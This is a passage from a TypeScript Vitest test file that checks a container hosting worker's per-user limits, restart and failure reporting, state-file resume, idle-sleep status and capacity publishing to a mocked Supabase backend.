    const a = s1.keyOf(OWNER_A, "padel");
    const b = s1.keyOf(OWNER_B, "padel");
    expect(a).not.toBe(b);
    // The gateway is given the worker's name; the database is asked about the project's id.
    expect(s1.projectOf(a)).toBe("padel");
    expect(s1.projectOf(b)).toBe("padel");
    expect(s1.projectOf("padel")).toBeNull();
    expect(s1.projectOf(`padel_${"0".repeat(12)}`)).toBeNull();
    backend.add(OWNER_A, "padel", "deploy");
    await s1.runOnce();
    const s2 = serviceFor(controllerFor(), { stateFile });
    await s2.resume();
    expect(s2.projectOf(a)).toBe("padel");
    expect(s2.ownerOf(a)).toBe(OWNER_A);
  });

  it("refuses over a person's limit, and restarts in place", async () => {
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), check: () => Promise.resolve({ state: "basic", checks: [] }), maxPerUser: 1, ownerOf: (k): string | null => s.ownerOf(k) });
    const s: HostingService = serviceFor(controller);
    files[`${OWNER_A}/golf`] = NODE;
    const restart = vi.spyOn(controller, "restart");
    const stop = vi.spyOn(controller, "stop");
    for (const [p, a] of [["padel", "deploy"], ["golf", "deploy"], ["padel", "restart"]] as const) {
      backend.add(OWNER_A, p, a);
      await s.runOnce();
    }
    expect(backend.finished.map((f) => f.message)).toEqual([running(1), "You already run 1 server app, which is your limit. Stop one of yours first.", "Restarted."]);
    expect(restart).toHaveBeenCalledTimes(1);
    expect(stop).not.toHaveBeenCalled();
  });

  it("says a start failed when it did", async () => {
    let healthy = true;
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(healthy), check: () => Promise.resolve({ state: "basic", checks: [] }) });
    const s = serviceFor(controller);
    for (const a of ["deploy", "stop", "start", "restart"] as const) {
      if (a === "start") healthy = false;
      backend.add(OWNER_A, "padel", a);
      await s.runOnce();
    }
    expect(backend.finished.map((f) => f.status)).toEqual(["done", "done", "failed", "failed"]);
    expect(backend.last().message).toMatch(/did not answer/);
  });

  it("sends a report again when it did not arrive, and finishes the request although reporting and the state file fail", async () => {
    const real = backend.report;
    backend.report = () => Promise.reject(new Error("db down"));
    const errors: string[] = [];
    const s = new HostingService({ controller: controllerFor(), backend, source, worker: "w1", workdir: path.join(tmp, "work"), stateFile: path.join(tmp, "nowhere", "state.json"), urlOf: () => null, onError: (w) => errors.push(w) });
    backend.add(OWNER_A, "padel", "deploy");
    expect(await s.runOnce()).toBe(true);
    expect(backend.last()).toMatchObject({ status: "done" });
    expect(errors.some((e) => e.startsWith("report "))).toBe(true);
    expect(errors).toContain("state file");
    backend.report = real;
    await s.sync();
    expect(backend.reports).toHaveLength(1);
    await s.sync();
    expect(backend.reports).toHaveLength(1);
  });

  it("tells the database everything again every five minutes, so that what drifted there heals", async () => {
    let wall = 10_000_000;
    const spy = vi.spyOn(Date, "now").mockImplementation(() => wall);
    try {
      const s = serviceFor();
      backend.add(OWNER_A, "padel", "deploy");
      await s.runOnce();
      // Only a database that has the hosting overview is told the same again (its updated_at then stands still).
      Object.assign(backend, { reportCapacity: () => Promise.resolve(true) });
      await s.publishCapacity();
      const before = backend.reports.length;
      wall += 299_000;
      await s.sync();
      expect(backend.reports).toHaveLength(before);
      wall += 2_000;
      await s.sync();
      expect(backend.reports).toHaveLength(before + 1);
    } finally {
      spy.mockRestore();
    }
  });

  it("says a project is asleep only while it is stopped for being idle, not while something new is being built for it", async () => {
    let building: (() => void) | null = null;
    const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), idleStopMs: 60_000, check: () => Promise.resolve({ state: "basic", checks: [] }), onProgress: () => building?.() });
    const s = serviceFor(controller);
    backend.add(OWNER_A, "padel", "deploy");
    await s.runOnce();
    now += 61_000;
    await controller.tick();
    await s.sync();
    expect(backend.reports.at(-1)!.status).toMatchObject({ state: "running", asleep: true, version: 1, kind: "container" });
    building = () => void s.progress(s.keyOf(OWNER_A, "padel"));
    backend.add(OWNER_A, "padel", "deploy");
    const before = backend.reports.length;
    await s.runOnce();
    expect(backend.reports[before]!.status).not.toHaveProperty("asleep");
    expect(backend.reports[before]!.status.state).not.toBe("running");
  });

  it("publishes what is taken when it changes and at least every minute", async () => {
    let wall = 10_000_000;
    const spy = vi.spyOn(Date, "now").mockImplementation(() => wall);
    try {
      const sent: unknown[] = [];
      let down = true;
      Object.assign(backend, { reportCapacity: (worker: string, capacity: unknown) => (down ? Promise.reject(new Error("db down")) : (sent.push([worker, capacity]), Promise.resolve())) });
      const errors: string[] = [];
      const controller = new HostingController({ docker, root: path.join(tmp, "hosting"), user: "1000:1000", now: () => now, sleep: () => Promise.resolve(), healthAttempts: 2, probe: () => Promise.resolve(true), check: () => Promise.resolve({ state: "basic", checks: [] }), ownerOf: (k): string | null => s.ownerOf(k) });
      const s: HostingService = new HostingService({ controller, backend, source, worker: "w1", workdir: path.join(tmp, "work"), urlOf: () => null, onError: (w) => errors.push(w) });
      await s.publishCapacity();
      expect(errors).toEqual(["capacity"]);
      down = false;
      await s.publishCapacity();
      await s.publishCapacity();
      expect(sent).toHaveLength(1);
      backend.add(OWNER_A, "padel", "deploy");
      await s.runOnce();
      await s.publishCapacity();
      expect(sent.at(-1)).toEqual(["w1", { containers: { used: 1, max: 3, perUser: 3 }, sites: { used: 0, max: 50, perUser: 10 }, owners: { [OWNER_A]: { containers: 1, sites: 0 } }, held: [`${OWNER_A}/padel`] }]);
      wall += 61_000;
      await s.publishCapacity();
      expect(sent).toHaveLength(3);
    } finally {
      spy.mockRestore();
    }
  });

  it("asks a database without the capacity function again only after ten minutes", async () => {
    let wall = 10_000_000;
    const spy = vi.spyOn(Date, "now").mockImplementation(() => wall);
    try {
      const seen: unknown[] = [];
      let status = 404;
      const b = new SupabaseHostingBackend({ url: "https://db.test", apiKey: "pub", workerToken: "tok", fetch: ((url: string, init: { body: string }) => (seen.push([url.split("/").pop(), JSON.parse(init.body)]), Promise.resolve({ ok: status === 200, status, text: () => Promise.resolve("") }))) as never });
      const capacity = { containers: { used: 0, max: 1, perUser: 1 }, sites: { used: 0, max: 1, perUser: 1 }, owners: {}, held: [] };
      await b.reportCapacity("w1", capacity);
      await b.reportCapacity("w1", capacity);
      expect(seen).toEqual([["hosting_capacity_report", { p_worker: "w1", p_capacity: capacity }]]);
      wall += 600_001;
      status = 500;
      await expect(b.reportCapacity("w1", capacity)).rejects.toThrow(/500/);
    } finally {
      spy.mockRestore();
    }
  });
});
